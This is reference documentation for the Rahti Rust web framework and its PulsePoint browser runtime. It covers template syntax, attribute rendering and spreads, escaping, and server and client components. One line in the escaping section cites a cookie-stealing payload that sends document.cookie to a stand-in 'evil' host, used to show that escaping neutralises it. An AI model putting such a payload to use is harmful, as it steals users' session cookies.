# Rendering and Components

## Templates

Format with `cargo rahti fmt`, which formats Rust and authored markup, and
verify with `cargo rahti fmt --check`. Use four-space nesting, separate lines for
nested elements, and wrapped long attribute lists. Keep `{…}` contents intact; a long expression
may exceed the line width.
Keep visible spaces inside quoted text. See "Formatting authored markup" in
`configuration-and-tooling.md` for the scope and preservation rules.

A template is markup written as Rust tokens: `html! { … }`. Only a `<script>`
or `<style>` body is a string — one raw string literal.

```rust
html! {
    <section class="card">
        <h1>{pp.props.serverTitle}</h1>
        <p>"Don't worry — text is a quoted string."</p>
        <button onclick={setCount(count + 1)} hidden={done}>"Clicked "{count}" times"</button>
        <script>r##"
            // Plain JavaScript: 'single quotes', `templates` and "#fff" all work.
            const [count, setCount] = pp.state(pp.props.initialCount);
            const done = false;
        "##</script>
    </section>
}
```

The markup is tokens, so Rust tooling reads it: a Rust error is reported on
the exact token, and `html!` works inside `macro_rules!` like any other macro.
JavaScript and CSS go in a raw string, where nothing is lexed as Rust. One
brace stands out from the HTML, and what it holds says who evaluates it:

| Syntax | Owner | Evaluation time |
| --- | --- | --- |
| `{pp.props.name}`, alone | Rust/Rahti: the value `name` binds | server render |
| `{javascript_expression}` | PulsePoint | browser render |

`pp.props.serverTitle` is the Rust `server_title`: the first name is the
binding's, in camelCase, and what follows it is the value's fields. A route
file's JavaScript reads the same names, `pp.props.initialCount`, as JSON the
server sends (see "Server Values and Client Code" in `pulsepoint.md`).

- **Text** is a quoted string, `<p>"Hello"</p>`, written to the page as it is
  — apostrophes, `#` and any punctuation included. Write every piece of text
  quoted. Several pieces sit side by
  side: `"Clicked "{count}" times"`. Whitespace between tokens is never text,
  so a space that belongs on the page goes inside the quotes. Inside the
  quotes a `<`, `>` or bare `&` is escaped for you, and a character reference
  such as `&lt;` or `&amp;` passes through as written. Write a literal brace
  as `&#123;`/`&#125;`.
- **Attributes** are written as in HTML. A literal value is a quoted string,
  `class="card"`; a PulsePoint binding is a braced expression, `hidden={!open}`;
  a Rust value is `{pp.props.name}`, `href={pp.props.url}`. A handler is a binding,
  `onclick={save()}` — a quoted handler is a compile error naming that form.
- **A binding is JavaScript the Rust lexer reads as tokens**, then copies
  through exactly as written. Use double-quoted strings inside one, `"a"`; a
  multi-character `'…'` string or a template literal does not lex, so logic
  that needs them belongs in the script as a named function. A backtick in
  a binding is rustc's ``unknown start of token: ` ``; write
  `"Hello "{name}` as text, `title={"Hello " + name}` in an attribute, and
  the template literal itself in the script (see "Template Literals" in
  `pulsepoint.md`).
- **`<script>` and `<style>`** bodies are always written `r##"…"##` and reach
  the browser exactly as written — quotes, `"#fff"`, `querySelector("#id")`,
  template literals and comments included. Two `#`s is the one spelling:
  `html!` refuses `r"…"` and `r#"…"#` with that form. Only a body that itself
  contains `"##` takes a third, `r###"…"###`. A route file's script reads a
  Rust value as `pp.props.name` (see "Escaping and Trusted Markup"). A body
  written as tokens is a compile error.
- **Comments** are Rust comments, `// …`, and are not sent to the browser.
- **A template built in Rust** is another `html!`, bound above the template
  and placed by its name:
  `let items = Html::concat(rows.iter().map(|row| html! { <li>{pp.props.row}</li> }));`
  and `<ul>{pp.props.items}</ul>`. It lands in the template that places it
  and reads that file's scope; see "Names a Block Can Read" in
  `pulsepoint.md`. Prefer a component, or a list with no client code.
- **A `macro_rules!` variable** substitutes wherever the markup is tokens: a
  tag name (`<$tag>`), an attribute value (`title=$label`), text (`$text`),
  a Rust value (`{pp.props.$value}`, the value the macro is handed), and
  inside a `{…}` binding, where the rest of the binding stays as written:

  ```rust
  macro_rules! dot {
      ($i:literal) => {
          html! { <circle cx={points[$i]?.x} cy={points[$i]?.y} r="3"></circle> }
      };
  }

  dot!(0) // <circle cx="{points[0]?.x}" cy="{points[0]?.y}" r="3"></circle>
  ```

  The `html!` a macro writes is a template built on its own, whatever
  template the macro is called in: `points` is read in the file whose
  template the circle lands in.

  Nothing is substituted inside a string, which is Rust's rule for every
  macro: a `<script>` or `<style>` body, quoted text, and a quoted attribute
  value keep `$i` as those two characters. To pass a value into a script,
  bind it in the macro above the template, `let index = $i;`, and read it in
  the script, `const index = pp.props.index;`. A repetition `$(…)*`
  inside a `{…}` binding is refused (`RAHTI_MACRO_VARIABLE`); pass the whole
  binding, braces included, as one `tt` variable — `cx=$cx`, called as
  `dot!({points[0]?.x})`. Prefer a component with typed props to a macro
  whenever the variable is a value and not a piece of syntax.

Compute values in plain Rust above the template and read them by name:
`let title = user.profile().display_name();` and `{pp.props.title}`. A call,
a macro or any other expression is never written in the braces, which hold a
name and its fields: the template stays readable, and every error —
`html!`'s own or rustc's — is reported on the token that caused it.

The two print differently. `{pp.props.name}` renders a Rust value through
`Render`, so `false` renders `false`. `Render` is implemented for `Html`,
`&str`, `String`, `char`, `bool`, the integer and float types, a reference to
any of them, and an `Option` of any of them. Any other type — a `Uuid`, a
date, a `Cow<str>` — is an unsatisfied `Render` bound at the value:
bind `let text = value.to_string();` above the template, or format the value
there another way. A JavaScript `{…}` serializes its result the way
React serializes a JSX child, so a `bool` or an `Option::None` seeded into the
browser renders as *nothing at all* — a correct value with no visible output.
The complete table, including the attribute rules, is under "Value Rendering"
in `pulsepoint.md`; read it before binding a value that is not a string or a
number.

## Roots, Raw-Text Elements, and Attributes

An `html!` block produces one rooted markup value. A document doctype may
precede the document root. Void elements are self-closing in authored markup.

Attribute forms:

```rust
<a href={pp.props.url}>{pp.props.label}</a>
<input value={name} oninput={setName(target.value)} />
```

A PulsePoint binding is a braced expression; a Rust value is
`{pp.props.name}`. Rahti quotes dynamic attributes in emitted HTML, and
client expressions remain present for PulsePoint. A bare `true`, `false` or
negative number is not an attribute value — `disabled=true` is a compile
error: write the bare attribute `disabled`, or bind the value in a `let` and
write `disabled={pp.props.locked}`.

An attribute name is written as it appears in markup: letters, digits, `-`,
and `:` for a namespace prefix — `data-user-id`, `aria-label`, `xlink:href`,
`xml:space`.

### Whether an Attribute Is Written

A Rust value, `name={pp.props.value}`, decides whether its attribute
appears at all.

| Value | Renders |
| --- | --- |
| anything ordinary | `name="value"` |
| `Option::None` | nothing |
| `Option::Some(v)` | whatever `v` renders |
| `true` on a boolean attribute | `name=""` |
| `false` on a boolean attribute | nothing |
| `true` / `false` anywhere else | `name="true"` / `name="false"` |

```rust
<a href={pp.props.maybeUrl}>"Profile"</a>          // no href when None
<input disabled={pp.props.isLocked} />             // no disabled when false
<span aria-hidden={pp.props.decorative}>"…"</span> // aria-hidden="false" when false
```

A *boolean attribute* is one HTML reads by presence, and which one that is
depends on the name — decided at compile time, not by the value's type. The
list is the HTML specification's, with `download` and `hidden`, which are
written the same way: `allowfullscreen`, `async`, `autofocus`,
`autoplay`, `checked`, `controls`, `default`, `defer`, `disabled`, `download`,
`formnovalidate`, `hidden`, `inert`, `ismap`, `itemscope`, `loop`, `multiple`,
`muted`, `nomodule`, `novalidate`, `open`, `playsinline`, `readonly`,
`required`, `reversed`, `selected`, and the three `shadowroot*` attributes.

What is *not* on it matters as much. `aria-*` attributes are enumerated:
`aria-hidden="false"` is a different thing from no `aria-hidden` at all, and
dropping it would change what a screen reader announces. So are
`contenteditable`, `draggable`, `spellcheck`, `translate` and `autocomplete`,
which read their values as words. A `bool` written on any of them renders as
the word it is.

Nothing here changes a literal: `<input required>` and `hidden="until-found"`
are written exactly as typed.

### Spreading Attributes

`{...pp.props.name}` writes a set of attributes computed in Rust:

```rust
let extra = Attrs::new().set("id", "avatar").unset("stroke-width");

html! {
    <svg class="size-4" stroke-width="2" {...pp.props.extra}>"…"</svg>
}
```

```html
<svg class="size-4" id="avatar">…</svg>
```

In a route file or a server component, a spread of `pp.props.name` and
nothing else is the server spread: the Rust value, spread when the page is
rendered. Any other `{...object}` is the client spread: PulsePoint spreads a
JavaScript object from the block's script in the browser, and follows it as
state changes (see "Template syntax" in `pulsepoint.md`). The client spread
reads only names the block's script declares (`RAHTI_UNKNOWN_NAME`); braces
without the three dots, or a second spread on one element, are refused
(`RAHTI_SPREAD_SYNTAX`). In a
client component, `{...pp.props.rest}` is the client spread of the object its
tag is given.

An attribute written later replaces one written earlier, in place, so where
the spread sits is what it means: after the attributes it overrides them,
before them it supplies defaults. `Attrs::unset` removes an attribute
outright, which no value can express.

The server spread takes anything implementing `Attributes`: `Attrs`, pairs
in an array, slice, `Vec` or map, and an `Option` of any of them, so a spread
that is sometimes nothing is `{...pp.props.maybe}` rather than a branch
around the tag. A
`HashMap` spreads in sorted order, because markup that changes between two
runs of the same code cannot be reviewed.

Names are validated and values escaped, the same as everywhere else, braces
included: a spread value is data and never opens a client expression. A name
markup cannot carry is dropped and reported through `debug_assert!`:
development says so, and a release build serves the page without that one
attribute. A native handler name is refused the same way: a spread never
writes `onclick`, or any other `on…`, from a string value, because the
runtime would run it as JavaScript. A handler is client code, written as a
binding in `html!`.

A client component's tag takes a JavaScript object's spread, as JSX does:
`<Card {...rest} title="Hi" />` hands the component every key of `rest` as
a prop. The rules:

- each key fills a prop the component declares, and its type is checked
  against the declaration by `cargo rahti check`: `{ count: "two" }` for
  `count: Option<Prop<u32>>` is a type error at the spread;
- a spread fills only a prop a tag may leave out, an `Option<Prop<T>>`, an
  `Option<Callback<T>>` or a Rust value with a default. A prop the tag must
  pass is written by name (`RAHTI_PROP_MISSING`), since the compiler cannot
  see the object's keys;
- a prop written by name wins over the same key, wherever it is written, and
  a tag the server renders writes every Rust parameter by name, so there a
  spread fills only `Prop` and `Callback` parameters;
- `key` and `children` are the tag's own and are never spread, and a tag
  spreads one object: join two in the script, `const props = { ...a, ...b };`.

A server component renders on the server, where no JavaScript object
exists, so its tag takes no spread (`RAHTI_CLIENT_CODE_ON_SERVER_COMPONENT`).
A set of attributes computed in Rust cannot say which parameters it fills,
so `{...pp.props.attrs}` goes on no component's tag
(`RAHTI_SPREAD_ON_COMPONENT`). A server component that forwards attributes
declares `attrs: Attrs`, the caller passes `attrs={pp.props.attrs}`, and the
component spreads it on the element it renders, `<section
{...pp.props.attrs}>`. A client component holds no Rust set of attributes:
its template is sent to the browser once, and a Rust set of attributes
differs per tag, so `attrs: Attrs` on one is refused
(`RAHTI_CLIENT_PROP_TYPE`).

A prop on a component's tag is named as Rust names the parameter it fills,
or as the browser reads a `{…}` prop: `aria_label={label}` is read as
`pp.props.ariaLabel`. An HTML spelling such as `data-id` or `aria-label` is
refused on a tag (`RAHTI_COMPONENT_ATTRIBUTE`); the component writes the
attribute on its element, `aria-label={pp.props.ariaLabel}`, or takes a set
through an `attrs` prop.

Client code is written in `html!` and nowhere else: that is where it is
compiled into the application, and the browser runtime runs nothing that was
not, so a binding a component assembled from a Rust string would never run.
Combine attribute sets with `merge` and `only`:

```rust
let attrs = Attrs::new().set("title", "{not code}"); // data: braces escaped
let merged = own.merge(&caller);                     // last-wins
let aria = caller.only(|name| name.starts_with("aria-"));
```

`attrs.get("class")` and `attrs.names()` read what a caller's set carries
before a component adds to it.

`<script>` and `<style>` bodies are raw text. Browser JavaScript/CSS braces
remain literal. A route file's `<script>` reads Rust values as `pp.props`;
a `<style>` reads none.

### Class composition and Tailwind conflicts

`Attrs::merge` combines attribute sets, last attribute wins. It does not
merge the Tailwind utilities inside a `class` value. A Rust helper that
joins class strings also does not resolve CSS conflicts. In Tailwind
projects, use the existing browser `twMerge` in a compiled binding or script;
do not add a Rust merger or construct a binding by formatting a Rust string.
Read server class data as `pp.props.name` in the script and bind an element
inside that script's root. For the complete example, helper availability,
and CSS-engine rules, read "Tailwind class merging: agent contract" in
`configuration-and-tooling.md`.

### Scripts

A `<script>` body is JavaScript exactly as written — comments, single
quotes, template literals and regex literals included:

```rust
html! {
    <section>
        <p>{greeting}</p>
        <script>r##"
            // Comments stay.
            const name = pp.props.user.name;
            const [greeting, setGreeting] = pp.state(`Hello, ${name}!`);
            const color = "#4f46e5";
        "##</script>
    </section>
}
```

A bare `<script>` is its file's script: a route file's, or a client
component's. `html!` compiles it when the application is built, and the
template carries only an empty element naming it,
`<script pp-script="…" pp-data='[…]'></script>`; the browser runtime runs the
compiled function from the client registry. JavaScript that is not valid is a
compile error on the template.

In a route file's script, and in its bindings and handlers, `pp.props.name`
reads the Rust value `name`. Each value read is written once as JSON into
the element's `pp-data`, cut down to the fields the file reads, and the
compiled script reads it from there, so `pp.props.name` goes where a
JavaScript value goes — `const name = pp.props.user.name;`,
`pp.state(pp.props.count)`. A client component's script reads its props the
same way, from its tag (see "Server and Client Components").

A data block, `<script type="application/json">` or
`<script type="application/ld+json">`, is not a component script. It holds
either text, `r##"…"##`, written as it stands, or exactly one Rust value,
`{pp.props.data}`, written as JSON; any other binding in it is refused
(`RAHTI_DATA_SCRIPT`). Code the browser loads is imported by
`public/js/app.js`; keep large modules in `public/js/` and load them with
`import()`.

### What `{pp.props.…}` Accepts

A value of a type its place cannot write is a compile error that names the
form to write, and ends with the `cargo rahti explain` command for it.

| Place | Accepts | Anything else |
| --- | --- | --- |
| Markup and attribute values, `<p>{pp.props.value}</p>`, `title={pp.props.value}` | a string, a number, a `bool`, a `char`, `Html`, an `Option` of one | a field of it, a `let` holding `value.to_string()`, or `Html::concat(…)` in a `let` for a list (`RAHTI_RENDER`) |
| JavaScript in a route file, `const row = pp.props.value;`, and a data block's `{pp.props.value}` | any value whose type implements `serde::Serialize`: a string, a number, a `bool`, a `char`, a struct, a `Vec`, a map, an `Option` of one | derive `serde::Serialize` on the type (`RAHTI_RENDER_JS`) |
| A spread, `<div {...pp.props.value}>` | `Attrs`, an array, slice, `Vec` or map of `(name, value)` string pairs, an `Option` of one | name the attribute: `title={pp.props.value}` (`RAHTI_SPREAD`) |

```rust
pub struct Row {
    pub name: String,
}

// error: `Row` cannot be sent to the browser as `pp.props.row`
//        add `#[derive(serde::Serialize)]` to `Row`
const row = pp.props.row;

// compiles once the struct derives it
#[derive(serde::Serialize)]
pub struct Row {
    pub name: String,
}
const row = pp.props.row;
```

`<p>{pp.props.name}</p>`, `title={pp.props.name}`,
`<Badge text={pp.props.name} />` and `const rows = pp.props.rows;` all read
the same Rust value, worked out once on the server. What sits between the
braces is only ever a name and its fields; anything else in a `{…}` is
JavaScript, evaluated in the browser.

rustc underlines the value the error is about in markup, in an attribute
and in a spread. A value read in a `<script>` is inside one string, so its
error is reported at the line that script's `r##"` opens on, and names the
type that was written.

## Escaping and Trusted Markup

Rust strings and values are escaped in text and attribute position. Attributes
also escape quotes. Braces are escaped too, as `&#123;` and `&#125;`, so a
stored value such as `{fetch('//evil/' + document.cookie)}` shows as text and
never even looks like a binding. The escaping is what protects it: the browser
runtime never compiles template text, but a live `{…}` it finds is still
looked up: a bare name reads the scope's state, and the exact source of a
compiled binding runs that binding.

- `Html::escape(text)` creates safe text markup.
- `Html::from_raw(raw)` trusts the caller completely; use only with sanitized
  or framework-authored markup. Its braces are not escaped, and the runtime
  evaluates a `{…}` in it when that is a bare name in scope or the exact source
  of a binding some template compiled — so never pass request data through it.
- `Html::empty()` represents no output.
- `Html::concat(iter)` joins several `Html` fragments in order.
- `Option<T: Render>` renders its value or nothing.

The values a route file's JavaScript reads as `pp.props` arrive as JSON: integers, floats and
booleans as numbers and booleans, strings and `char`s as JSON strings,
`Option::None` and a non-finite float as `null`, and structs, maps and lists
as objects and arrays. In a data block the same text is written in
place, with `<` neutralized so a value cannot close the script.

A `{…}` inside quoted text or a quoted attribute value is a compile error when
it holds a JavaScript expression — `"Hi {name}"`, `class="row {active}"` —
because the runtime would read it as code no template compiled. Write the
binding outside the quotes: `"Hi "{name}`, `class={"row " + active}`. Braces
around anything that is not an expression are text
(`data-config="{&quot;a&quot;: 1}"`). To show a brace as text, use a brace
character reference such as `"&#123;user&#125;"`; the macro protects it so the
browser runtime does not treat it as a binding.

A dollar sign before a binding is a dollar sign and a binding: `"$"{price}`
renders `$10.00`, as does a value ending in `$`, as in `{pp.props.symbol}{price}`, and
a reference such as `"&#36;"{price}`. PulsePoint keeps a `${…}` it reads in a
loop row as literal text, so `html!` writes the sign as a binding of its own,
`{"$"}{price}`, which compiles into the client registry like any other. To show
the placeholder itself, write `"$&#123;price&#125;"`.

A template reaches the browser as text inside the page's description, which
the runtime reads with its own scanner rather than the HTML parser, so a
value's braces are escaped one layer, `&#123;`, and a brace reference
written in the markup is shown as a brace. `<head>` is served as written and
parsed once, and shows `&#123;` as a brace too.

## Components

A component is an ordinary PascalCase Rust function, in a snake_case file
under `src/components/`: `Card` in `card.rs`, `NodeCard` in `node_card.rs`.
The file's name is its module's, so the build refuses `NodeCard.rs` and names
the file to rename it to.

```rust
use crate::rahti::{Html, component, html};

#[component]
pub fn Card(title: &str, children: Html) -> Html {
    html! {
        <section>
            <h2>{pp.props.title}</h2>
            {pp.props.children}
        </section>
    }
}
```

Call it as a tag. A tag name starting with a capital letter is a component
(no HTML tag starts uppercase) and its attributes name the function's
parameters:

```rust
<Card title="Profile">
    <p>"Ada"</p>
</Card>
```

Every component is written this way, by its function's name, whether it
renders on the server or in the browser (see "Server and Client Components"
below). The tag resolves to the PascalCase item in scope, so the file's own
`use` is what a tag names: `use rahti_ui::Button;` makes `<Button>` that
component, and an aliased import (`use lib::Button as Installed;` →
`<Installed … />`) carries it along. A tag no item answers is rustc's
"cannot find type" at the tag.

A tag writes its values as TSX does: text quoted, everything else in
braces. Text is `title="Profile"`. A number or a `bool` is a braced
literal, `count={3}`, `offset={-3}`, `ratio={1.5}`, `open={false}`, and a
bare prop is the shorthand for `{true}`: `<Card wide>` passes `wide: true`.
A literal means the same in Rust and in JavaScript, so it fills a Rust
parameter (`count: u32`) and a `Prop<u32>` alike; a float parameter takes a
float literal, `{1.0}`. An unbraced `count=3` or `open=false` is refused
(`RAHTI_UNBRACED_LITERAL`), and so is a number the browser would read
otherwise, `{0xff}`, `{3u8}` or `{1e3}`. `{pp.props.name}` passes a value
bound above the template. Any other `{…}` on a tag is client code handed
to a client component; see "Server and Client Components".

A tag passes the value as it is bound, the way the call would: a `&str`
parameter takes a `&str`, so an owned `String` is borrowed above the
template, `let title = owned.as_str();`, and a `&[T]` parameter takes
`let rows = list.as_slice();`. A value of another type is reported at that
value: `count={pp.props.row}` for `count: u32` is `mismatched types`,
underlined at the value.

A tag takes its props by value, as a call takes its arguments. A value the
template reads once is moved into its tag; one it reads again, at a second
tag or in its markup, is handed to each tag as a clone, so
`<Card item={pp.props.item} />` may be written twice with one `item`. Its
type is then `Clone`, as a struct a template reads is.

A prop is written on the tag by its parameter's name, also when that name is
a Rust keyword: `<Input type="number" />`, `<Label for="email" />`. The raw
identifier belongs only in the component's declaration and body,
`r#type: &str`, and never on the tag, where `html!` refuses
`r#type="number"` (`RAHTI_RAW_PROP_NAME`):

```rust
use crate::rahti::{Html, component, html};

#[component]
pub fn Input(r#type: &str, name: &str) -> Html {
    html! {
        <input type={pp.props.type} name={pp.props.name} />
    }
}
```

```rust
<Input type="number" name="quantity" />
```

The tag form is compile-time sugar over the function call. `Card` is still an
ordinary function, and the call form is what expression contexts use: a
loop, a condition, a `map`, bound above the template and placed by name:

```rust
let cards = Html::concat(users.iter().map(|user| Card(&user.name, Html::empty())));
html! { <div>{pp.props.cards}</div> }
```

An omitted prop takes its type's `Default` (`""`, `false`, `0`, `None`,
`Html::empty()`), so a forgotten prop compiles and renders that default.
Every parameter's type therefore has a `Default`, passed or omitted, and
`#[component]` checks each one at its type: a parameter whose type has none
is `Default` not implemented, "required by a bound in
`a_tag_may_leave_out_this_prop_so_its_type_has_a_default`", at that
parameter. Derive `Default` on a struct a component takes. A parameter such
as `&User`, `&Vec<T>` or `impl Fn` has none: declare it as an `Option`
(`user: Option<&User>`, passed as `user={pp.props.user}` from
`let user = Some(&account);`), or call the component with the call form.
The other prop mistakes fail with rustc's ordinary struct-literal errors: an
unknown one is "no field named", a doubled one is "specified more than
once". Behind the tag, `#[component]` generates a hidden props struct
sharing the function's name; the one `use` that imports the component
imports both.

Rules (`RAHTI_COMPONENT_FORM`):

- use `#[component]` with no arguments, on a free function;
- name the function in PascalCase: the capital is what makes a tag resolve
  to it;
- return `Html`, and end every branch in the `html!` value being returned;
- take props as normal typed Rust arguments, and children as
  `children: Html`;
- keep one root: a literal element, or for a server component also a single
  component tag (see "Composition") or a `<>…</>` fragment (see
  "Fragments").

## Server and Client Components

A component is one of two kinds, decided by what its template holds:

| Kind | Its template | Where it renders | Its tag |
| --- | --- | --- | --- |
| server component | no `<script>`, no JavaScript reading `pp.props`, no `Prop` or `Callback` its markup reads | on the server, into the markup of the template that places it | Rust props only |
| client component | a `<script>`, JavaScript reading `pp.props`, or a `Prop` or `Callback` its markup reads | in the browser, from one definition | Rust props, `{…}` client props, callbacks, `key`, `pp-ref` |

Both are written the same way and called the same way, `<Card … />`. Both
read a Rust value as `{pp.props.name}`: a server component renders it from
what its function binds — a parameter, a `let`, a pattern's name — and a
client component reads it from its tag. A component becomes a client
component the moment its template gains a `<script>` or JavaScript that
reads `pp.props` (`{pp.props.rows.length}`, a handler), and nothing else is
written differently.

### Server components

A server component runs in Rust when its tag is rendered: any Rust works in
it, a `match`, a loop, a formatted date. Its markup lands in the template of
the file that places it, so a `{…}` binding in it reads that file's scope,
as if it had been written there. A badge that writes its `text: &str` into
a `<span>` is a server component, and a hundred of them in a list cost a
hundred spans and nothing else.

A server component has no scope of its own, so its tag takes no `{…}`, no
`key` and no `pp-ref` (`RAHTI_CLIENT_CODE_ON_SERVER_COMPONENT`; the compiler
reports the tag as failing `rahti::client::TakesClientCode`). Pass a Rust
value as `{pp.props.value}`, write the binding in the markup it places, or
give the component a `<script>`:

```rust
<Card title={heading} />             // refused: Card has no scope to evaluate it in
<Card title={pp.props.heading} />    // a Rust value
```

A name a server component reads as `{pp.props.name}` that its function never
binds is refused at the read (`RAHTI_PROP_UNDECLARED`), and a `Prop` its
markup never reads is refused on the parameter
(`RAHTI_BINDING_ON_SERVER_COMPONENT`).

A server component's markup holds no `<script>`
(`RAHTI_SCRIPT_IN_SERVER_MARKUP`): it renders inside whichever file places
it, and a `<script>` belongs to a file. The same holds for a helper's
`html!`, built in a `let` or a function.

### Client components

A client component is sent to the browser once, as its definition, and the
runtime renders every instance of it there. `html!` writes the definition
and, wherever the component is placed, its tag: `x-` and the function's name
in kebab case, so `DialogContent` is `<x-dialog-content>`. That tag is what
the inspector, a component's scoped `<style>` and a runtime message show; it
is never authored (`RAHTI_CLIENT_COMPONENT_NAME`), and a client component's
name is ASCII words so the tag names it back. Its definition key is its file
and function, `src/components/ui/dialog.rs#DialogContent`, and a runtime
message names it as `<x-dialog-content> (src/components/ui/dialog.rs#DialogContent)`.

```rust
use crate::rahti::client::Callback;
use crate::rahti::{Html, component, html};

#[component]
pub fn Counter(label: &str, start: i32, on_change: Callback<i32>) -> Html {
    html! {
        <div class="counter">
            <span>{pp.props.label}": "{count}</span>
            <button type="button" onclick={bump()}>"+"</button>
            <script>r##"
                const [count, setCount] = pp.state(pp.props.start);

                function bump() {
                    setCount(count + 1);
                    pp.props.onChange(count + 1);
                }
            "##</script>
        </div>
    }
}
```

```rust
<Counter label="Visits" start={3} on_change={(n) => setTotal(n)} />
// renders <x-counter label="Visits" start="{3}"> and the callback
```

Its parameters are its props, every one of them, as a React component's
props type is: the signature is the whole contract, and the compiler holds
each tag to it.

- **A parameter's type says how a tag passes it**:

  | Parameter | Passed on the tag | Read in the component |
  | --- | --- | --- |
  | `label: &str`, `start: i32`, a `Serialize` struct | `label="Visits"`, `start={3}`, `label={pp.props.name}` | `{pp.props.label}`, `pp.props.label` |
  | `value: rahti::client::Prop<String>` | `value={email}`, worked out in the writer's scope | `pp.props.value` |
  | `on_change: rahti::client::Callback<i32>` | `on_change={(n) => setTotal(n)}`, `on_change={setTotal}` | `pp.props.onChange(n)` |
  | `children: Html` | the markup between the tags | `{pp.props.children}` |

  A value the server knows serializes (`&str`, a number, a `bool`, a slice
  or `Vec`, an `Option`, a `Serialize` struct); anything else is refused
  (`RAHTI_CLIENT_PROP_TYPE`). A string is the attribute's text; anything
  else is written as a JSON binding, `start="{3}"`, which the runtime reads
  as that value and runs nothing to read. Markup is not a prop: take it as
  `children: Html`.
- **A `Prop` or a `Callback` is one its tag has to pass**: leaving it out
  stops the build at the tag (`RAHTI_PROP_MISSING`). In an `Option`,
  `value: Option<Prop<String>>` or `on_close: Option<Callback>`, a tag may
  leave it out, and the component reads it as possibly missing,
  `pp.props.value ?? ""`, `pp.props.onClose?.()`. A value the server knows
  may be left out and is then its type's default.
- **A tag passes nothing else**: a name no parameter has is a compile
  error at the tag, `` struct `Counter` has no field named `titel` ``, and a
  `{…}` handed to a value the server knows is refused, ``this tag hands it a
  `{…}` binding``: declare it `Prop<T>`.
- **The component reads nothing else**: a `pp.props.name` no parameter
  declares is refused in the component (`RAHTI_PROP_UNDECLARED`).
- **A parameter is sent under its browser name**: `user_name` is the
  attribute `user-name`, read as `pp.props.userName`.
- **In its markup, `{pp.props.param}` reads a parameter**, as a server
  component's would, and the browser reads it from the tag. A `let` of the
  function's body read the same way is worked out on the server for each tag
  and handed on the tag as a prop of its own name:
  `let initials = initials(user_name);` and `{pp.props.initials}` run
  `initials` in Rust where the tag renders. A field is read where its
  value is: `{pp.props.card.title}` of a `card: Prop<Card>` is read in the
  browser, and of a `card: Card` the server knows it is the Rust field,
  worked out per tag, so a misspelled field there stops the build.
- **Its script reads `pp.props.name`**, and it holds no data block with a
  Rust value and no spread of server attributes
  (`RAHTI_SERVER_VALUE_IN_CLIENT`): the script is sent as written, once.
- **`pp.props` is typed from the parameters, and from nothing else**:
  `start: i32` is a `number`, `label: &str` a `string`, `value:
  Prop<String>` a `string`, `on_change: Callback<i32>` a function of one
  `number`, and a name no parameter declares is a type error. A script that
  declares its own `@typedef … Props` is refused (`RAHTI_PROPS_TYPEDEF`);
  see "Typed props" in `pulsepoint.md`.
- **A `Prop` or `Callback` makes a client component**: its markup reads it,
  `{pp.props.value}` or `onclick={pp.props.onPick(id)}`, in the browser. A
  component that declares one and reads none has no browser scope to read it
  in (`RAHTI_BINDING_ON_SERVER_COMPONENT`).

A client component is one template:

- **One element is its root.** Its tag renders it, and its script goes
  inside it. A `<>…</>` root is refused; wrap the siblings in one element (a
  `<td>`, a `<tr>`, a `<g>` where the parent needs one).
- **One `html!`.** A function that returns one template or another by a
  Rust condition has no one template to send (`RAHTI_CLIENT_TEMPLATES`): the
  browser chooses, with `hidden={…}` or a `<template pp-for>`.
- **Its own `<style>`** is adopted once and scoped to its tag
  (`@scope (x-counter) { … }`), so `.label` in it styles only this
  component. Scoping needs a browser with `@scope`; see `stability.md`.
- **Its markup places client components only.** A server component renders
  on the server, and a client component's markup is rendered in the browser:
  place the server component in the page, layout or server component that
  places this one, and hand what it renders over as children. A client
  component whose markup reads a `let` of its body, worked out per tag,
  cannot be placed inside another client component's markup either, because
  there the browser renders its tag; read a parameter as
  `{pp.props.name}`, or work the value out in its script.

A client component tag is a custom element, and the browser's parser moves a
custom element out of a `<select>`, an `<optgroup>` and a `<colgroup>`, so
only a server component is placed there, and only a server component in a
`loading.rs`, which runs nothing (`RAHTI_MOVED_TAG`). Write the `<option>`s
or `<col>`s themselves, repeated with a `<template pp-for>`.

`<x-dynamic is={…}>` renders the client component its `is` prop names, a
tag chosen by a client value, `is={tab === "list" ? "x-list" : "x-grid"}`
(`RAHTI_DYNAMIC_IS`). It is the one `x-` tag that is authored. A component
chosen by a server value is a Rust `match`.

A tag is one component in a page. Two client components of one name are
both `<x-row>`, and where both reach one page, from a layout and its page or
through a component either writes, the browser renders the first for both;
the server says so in development (`RAHTI_TAG_TWO_COMPONENTS`). Rename one
of the functions: `AdminRow` is `<x-admin-row>`.

### What a client component's tag carries

| Written on the tag | What it is | Read in the component |
| --- | --- | --- |
| `title="Hi"`, `count={3}`, `title={pp.props.name}` | a Rust prop, checked against the parameter; a braced literal fills a `Prop<T>` too | `{pp.props.title}`, `pp.props.title` |
| `value={email}`, `aria_label={label}` | a client prop, for a `Prop<T>` parameter, evaluated in the writer's scope; a server value reaches one through the writer's script, `const email = pp.props.email;` then `value={email}`, since `value={pp.props.email}` is the Rust value, `mismatched types` for a `Prop<T>` | `pp.props.value`, `pp.props.ariaLabel` |
| `on_pick={(id) => choose(id)}`, `on_change={setEmail}` | a callback, for a `Callback<T>` parameter | `pp.props.onPick(id)` |
| `{...rest}` | every key of the writer's object, each a prop the tag may leave out, checked against its declared type; a prop written by name wins | `pp.props.title` for a `title` key |
| `key={row.id}` | the instance's identity in a list | not a prop |
| `pp-ref={dialog}` | the writer's ref, bound to the component's root element | not a prop |
| children between the tags | the writer's markup, placed at `{pp.props.children}` | not a prop |

Everything on the tag but `key` and `pp-ref` is a prop, and the element
carries none of them: a parameter may be named `title`, `tabindex` or
`hidden` without giving the component a tooltip, a tab stop or hiding it,
and an `id` or a `class` written there reaches the element only where the
component writes it. A native handler on the tag handles nothing, so `onclick={…}` there is
refused (`RAHTI_HANDLER_ON_COMPONENT`); a component tells its writer through
a callback, see "Callback props" in `pulsepoint.md`. A prop no parameter
takes is a compile error at the tag.

## Composition

A server component may render a component tag as its whole output:

```rust
#[component]
pub fn Spotlight(children: Html) -> Html {
    html! {
        <Card title="Spotlight">{pp.props.children}</Card>
    }
}
```

The wrapper renders on the server into what it places, so it adds no element
and no scope: exactly as a React wrapper that returns another component
contributes no DOM. A route file may be rooted in a component tag too; a
root layout keeps its literal `<html>` root, with components inside it.

A client component's root is an element, because the runtime renders it as
its tag. A wrapper around a client component that adds nothing of its own is
a server component; one that adds state wraps the inner tag in its own
element.

## Fragments

A server component that renders siblings may root itself in `<>…</>`:

```rust
#[component]
pub fn Pair(label: &str, children: Html) -> Html {
    html! {
        <>
            <dt>{pp.props.label}</dt>
            <dd>{pp.props.children}</dd>
        </>
    }
}
```

